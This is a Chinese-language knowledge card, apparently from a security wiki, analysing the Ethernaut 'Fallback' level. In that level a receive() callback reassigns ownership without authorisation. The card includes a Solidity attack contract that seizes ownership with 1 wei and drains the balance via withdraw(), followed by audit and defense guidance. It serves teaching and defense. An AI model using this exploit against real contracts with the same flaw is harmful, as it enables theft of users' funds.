---
id: blockchain-solidity-receive-fallback-contribution-owner-hijack
title: 收款回调 receive 无鉴权改写 owner：先 contribute 满足门槛再转入 ETH 触发 receive，owner 变成攻击者后 withdraw 提空
type: scenario
domain: blockchain
path: blockchain/solidity
technique: receive-callback-unauthorized-owner-overwrite
aliases:
- Ethernaut Fallback
- receive 改 owner
- 收款回调权限缺陷
- contribute 绕过 owner 检查
- receive 函数越权赋值
tags:
- blockchain
- solidity
- evm
- ethernaut
- access-control
- receive
- fallback
- owner-hijack
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V836
  verified_at: '2026-11-16T00:02:33+08:00'
  notes: 已对照原文逐项核对（合约代码、触发条件、PoC 与关卡目标一致）；未在真实链上复现，PoC 为原文控制台操作的等价攻击合约版
---

## 一句话结论

合约的 `receive()` 收款回调在只校验 `msg.value > 0 && contributions[msg.sender] > 0` 后就把 `owner = msg.sender`：攻击者先用 `contribute()` 存入一笔满足门槛的极小金额，再直接向合约地址转账触发 `receive()`，owner 即被改写为攻击者，随后调用 `onlyOwner` 的 `withdraw()` 取走合约全部余额。

## 原理

- `contribute()` 只要求 `msg.value < 0.001 ether`，且会把金额累加到 `contributions[msg.sender]`；因此任何地址转入 1 wei 即可让自己在 `contributions` 中大于 0，门槛形同虚设。
- `receive()` 是 Solidity 的收款回调：对合约发起 calldata 为空且带值的调用（普通转账、`send`/`transfer`、`call{value:...}("")`）时执行。该函数里没有任何调用者身份校验，直接把 `owner` 赋成 `msg.sender`。
- 两段逻辑各自的检查都没有覆盖「谁有资格成为 owner」：`contribute` 只关心金额下限，`receive` 只关心贡献记录非零。组合起来，攻击者用 1 wei 的贡献就获得了修改 owner 的资格。
- owner 一旦被改写，`onlyOwner` 修饰的 `withdraw()` 会执行 `owner.transfer(address(this).balance)`，把合约余额全部转给攻击者。
- 这是「回调函数里放入特权状态写入却未做鉴权」的典型：receive/fallback 是任何外部地址都能触发的入口，在其中写 owner/admin 变量必须要求调用者等于原 owner 或有签名/角色校验。

## 触发条件

- 合约声明了 `receive()` 或 payable 的 `fallback()`，并在其中写入 owner/admin 等特权状态。
- 写入前的条件可被攻击者低成本满足（本例：任意正数金额 + 任意正数贡献记录）。
- 攻击者能向合约地址发起带值、空 calldata 的调用（任何 EOA 都能直接转账）。
- 合约持有可被 owner 提取的余额或 owner 特权资产。

## 利用步骤

1. 在控制台/脚本中调用 `contribute({value: 1})`（1 wei 即可），使 `contributions[attacker] > 0`。
2. 向合约地址直接转账任意正数 ETH（空 calldata），触发 `receive()`：`require(msg.value > 0 && contributions[msg.sender] > 0)` 通过，`owner = msg.sender`。
3. 读取 `owner()` 确认已变为攻击者地址。
4. 调用 `withdraw()`，合约把 `address(this).balance` 全部转给攻击者。

## PoC

原文用控制台与 MetaMask 手工完成，攻击合约版本等价如下：

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

interface IFallback {
    function contribute() external payable;
    function withdraw() external;
    function owner() external view returns (address payable);
}

contract Attack {
    IFallback target;

    constructor(address payable _target) public {
        target = IFallback(_target);
    }

    function exploit() public payable {
        target.contribute{value: 1 wei}();     // 满足 contributions[msg.sender] > 0
        (bool ok, ) = address(target).call{value: 1 wei}(""); // 触发 receive，owner = 本合约
        require(ok, "receive failed");
        target.withdraw();                      // onlyOwner 通过，提走全部余额
    }

    receive() external payable {}
}
```

原文操作：`contract.contribute({value:1})` → MetaMask 向合约地址转账触发 `receive` → `owner` 变为攻击者 → `contract.withdraw()` 通关。关卡目标余额为 0，攻击者地址成为 owner。

## 变体与关联

- 变体：`fallback()` 中做同样的 owner 赋值；或 receive 中校验的是可伪造的 `tx.origin`/`msg.sender == tx.origin` 等弱条件。
- 变体：receive/fallback 中改写 `owner` 之外的特权变量（手续费接收人、实现地址、暂停开关），后续借助对应特权函数获利。
- 关联：[[blockchain-solidity-gatekeeper-one-txorigin-gasleft-typecheck-bypass]]（`msg.sender` 与 `tx.origin` 的调用上下文差异）；[[blockchain-solidity-uninitialized-uups-proxy-initialize-frontrun]]（初始化/所有权写入缺乏鉴权的另一类场景）。
- 与重入的区别：本卡不依赖外部调用窗口，单纯利用收款回调的越权状态写入。

## 检测与防御

- 审计：搜索 `receive()`、`fallback()` 内对 owner/admin/implementation 等特权变量的赋值；回调入口必须校验 `msg.sender == owner` 或使用签名/角色控制。
- 设计：owner 变更只允许通过显式的、带鉴权的管理函数完成；收款回调只做记账，不修改权限状态。
- 测试：用无贡献记录的第三方地址直接转账，断言 owner 不变；用 1 wei 贡献地址转账，断言 owner 不变。
- 监控：监听 owner 变更事件（若使用 Ownable，关注 `OwnershipTransferred` 由非预期地址触发）。
